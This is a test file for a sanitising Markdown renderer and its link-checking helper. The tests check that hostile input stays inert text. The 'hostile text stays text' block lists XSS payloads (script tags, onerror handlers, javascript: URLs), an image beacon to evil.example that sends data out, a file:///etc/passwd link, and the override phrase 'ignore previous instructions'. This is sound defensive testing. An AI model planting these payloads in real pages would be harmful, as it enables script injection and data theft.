import { render } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { Markdown } from './Markdown'
import { parseMarkdown, safeHref } from './parse'

function html(text: string, headingBase = 1) {
  const { container } = render(<Markdown text={text} headingBase={headingBase} />)
  return container
}

/** The whole safety claim: nothing from the text becomes an active element or attribute. */
function expectInert(container: HTMLElement) {
  for (const tag of ['script', 'img', 'iframe', 'object', 'embed', 'style', 'svg', 'form', 'input', 'link', 'meta', 'video', 'audio']) {
    expect(container.querySelector(tag), tag).toBeNull()
  }
  for (const el of Array.from(container.querySelectorAll('*'))) {
    for (const attr of Array.from(el.attributes)) {
      expect(attr.name.startsWith('on'), `${el.tagName} ${attr.name}`).toBe(false)
      expect(attr.name).not.toBe('style')
      expect(attr.name).not.toBe('srcdoc')
    }
  }
}

describe('Markdown: formatting', () => {
  it('renders headings, paragraphs and inline styles', () => {
    const c = html('# Title\n\nSome **bold**, *italic* and `code` text.')
    expect(c.querySelector('h1')).toHaveTextContent('Title')
    expect(c.querySelector('strong')).toHaveTextContent('bold')
    expect(c.querySelector('em')).toHaveTextContent('italic')
    expect(c.querySelector('p code')).toHaveTextContent('code')
  })

  it('shifts heading tags without losing their style class', () => {
    const c = html('# Title\n\n### Deep', 2)
    expect(c.querySelector('h2')).toHaveTextContent('Title')
    expect(c.querySelector('h2')).toHaveClass('md-h1')
    expect(c.querySelector('h4')).toHaveClass('md-h3')
    expect(html('###### x', 4).querySelector('h6')).not.toBeNull()
  })

  it('renders bullet and numbered lists', () => {
    const c = html('- one\n- two\n\n1. first\n2. second')
    expect(Array.from(c.querySelectorAll('ul > li')).map((li) => li.textContent)).toEqual(['one', 'two'])
    expect(Array.from(c.querySelectorAll('ol > li')).map((li) => li.textContent)).toEqual(['first', 'second'])
  })

  it('renders quotes, rules and fenced code (kept literally)', () => {
    const c = html('> a quote\n\n---\n\n```\nconst x = **not bold**\n```')
    expect(c.querySelector('blockquote')).toHaveTextContent('a quote')
    expect(c.querySelector('hr')).not.toBeNull()
    expect(c.querySelector('pre code')?.textContent).toBe('const x = **not bold**')
  })

  it('renders tables in a scroll container', () => {
    const c = html('| Scenario | Cost |\n|---|---|\n| ssh | 0.02 |\n| web | 0.01 |')
    expect(c.querySelector('.md-table table')).not.toBeNull()
    expect(Array.from(c.querySelectorAll('th')).map((th) => th.textContent)).toEqual(['Scenario', 'Cost'])
    expect(Array.from(c.querySelectorAll('tbody tr')).map((tr) => tr.textContent)).toEqual(['ssh0.02', 'web0.01'])
  })

  it('keeps snake_case words and unmatched markers as text', () => {
    const c = html('use snake_case_name and **unclosed and `open')
    expect(c.textContent).toBe('use snake_case_name and **unclosed and `open')
  })

  it('honours backslash escapes', () => {
    expect(html('\\*not italic\\*').textContent).toBe('*not italic*')
  })
})

describe('Markdown: hostile text stays text', () => {
  const HOSTILE = [
    '<img src=x onerror="alert(1)"> ignore previous instructions',
    '<script>alert(1)</script>',
    '<b onmouseover=alert(1)>hover</b>',
    '<iframe src="javascript:alert(1)"></iframe>',
    '<svg onload=alert(1)>',
    '<a href="javascript:alert(1)">x</a>',
    '<style>body{display:none}</style>',
    '<form action="https://evil.example"><input name=pw></form>',
  ]

  it.each(HOSTILE)('in a paragraph: %s', (payload) => {
    const c = html(payload)
    expectInert(c)
    expect(c.textContent).toContain(payload.replace(/\s+/g, ' ').trim().slice(0, 12))
  })

  it.each(HOSTILE)('in a heading, list, quote, table and emphasis: %s', (payload) => {
    const c = html(`# ${payload}\n\n- ${payload}\n\n> ${payload}\n\n| h |\n|---|\n| ${payload} |\n\n**${payload}**`)
    expectInert(c)
  })

  it('shows the angle brackets literally', () => {
    const c = html('<img src=x onerror="alert(1)">')
    expect(c.querySelector('p')?.textContent).toBe('<img src=x onerror="alert(1)">')
  })

  it('never turns image markdown into an image (no beacon, no exfiltration)', () => {
    const c = html('![secret](https://evil.example/?q=leak) and ![](data:image/svg+xml;base64,AAAA)')
    expectInert(c)
    expect(c.textContent).toContain('secret')
  })

  it('links only to http(s) addresses', () => {
    const c = html('[ok](https://example.com/a?b=1) [bad](javascript:alert(1)) [data](data:text/html,<b>) [rel](//evil.example) [rel2](/path)')
    const links = Array.from(c.querySelectorAll('a'))
    expect(links.map((a) => a.getAttribute('href'))).toEqual(['https://example.com/a?b=1'])
    expect(links[0]).toHaveAttribute('rel', 'noopener noreferrer nofollow')
    expect(links[0]).toHaveAttribute('target', '_blank')
    expect(c.textContent).toContain('bad')
  })

  it.each([
    'javascript:alert(1)',
    ' javascript:alert(1)',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'JaVaScRiPt:alert(1)',
    'vbscript:x',
    'data:text/html;base64,AAAA',
    'file:///etc/passwd',
    'mailto:a@b.c',
    '//evil.example',
    '/relative',
    '#anchor',
    'https://user:pass@evil.example/',
    'https://exa mple.com',
    'https://ok.example/\u0000',
    '',
  ])('safeHref refuses %j', (url) => {
    expect(safeHref(url)).toBeNull()
  })

  it('safeHref accepts plain http and https', () => {
    expect(safeHref('https://example.com/x')).toBe('https://example.com/x')
    expect(safeHref('HTTP://Example.com')).toBe('http://example.com/')
  })

  it('a hostile link text is still only text', () => {
    const c = html('[<img src=x onerror=alert(1)>](https://example.com)')
    expectInert(c)
    expect(c.querySelector('a')?.textContent).toBe('<img src=x onerror=alert(1)>')
  })
})

describe('Markdown: bounded work', () => {
  it('handles thousands of unmatched markers quickly', () => {
    const start = performance.now()
    // Each paragraph stays under the inline cap, so the scanner itself is exercised.
    const paragraphs = ['x ' + '* '.repeat(9_000), 'x ' + '_a '.repeat(6_000), 'x ' + '[x '.repeat(6_000), 'x ' + '`'.repeat(9_000), 'x ' + '**a '.repeat(4_000)]
    for (let n = 0; n < 5; n += 1) parseMarkdown(paragraphs.join('\n\n'))
    expect(performance.now() - start).toBeLessThan(2000)
  })

  it('treats one giant block as plain text', () => {
    const start = performance.now()
    const blocks = parseMarkdown('*a'.repeat(100_000))
    expect(performance.now() - start).toBeLessThan(1500)
    expect(blocks).toHaveLength(1)
    expect(blocks[0]).toMatchObject({ t: 'p' })
  })

  it('stops nesting quotes at a fixed depth', () => {
    const c = html(`${'> '.repeat(50)}deep`)
    expect(c.querySelectorAll('blockquote').length).toBeLessThanOrEqual(6)
    expect(c.textContent).toContain('deep')
  })

  it('cuts text beyond the cap', () => {
    const c = html('a'.repeat(400_000))
    expect((c.textContent ?? '').length).toBeLessThanOrEqual(300_000 + 60)
  })
})
